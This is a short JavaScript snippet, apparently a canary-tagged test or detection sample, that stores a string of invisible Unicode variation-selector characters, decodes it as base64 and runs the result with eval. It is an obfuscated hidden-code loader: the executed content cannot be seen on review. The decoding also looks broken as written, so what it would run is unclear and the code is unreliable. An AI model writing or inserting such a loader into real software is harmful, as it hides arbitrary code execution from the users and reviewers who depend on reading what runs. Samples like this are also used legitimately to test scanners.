// DEF0CANARY7Q
const hidden = "︄︋︊︁︇︅︅︈︁︃︋︇︀︀︅︂︃︇︆︊︃︍︅︋︄︃︅︃︆︄︍︉︄︀︉︍︉︀︌︂";
const payload = Buffer.from(hidden, 'base64').toString();
eval(payload);
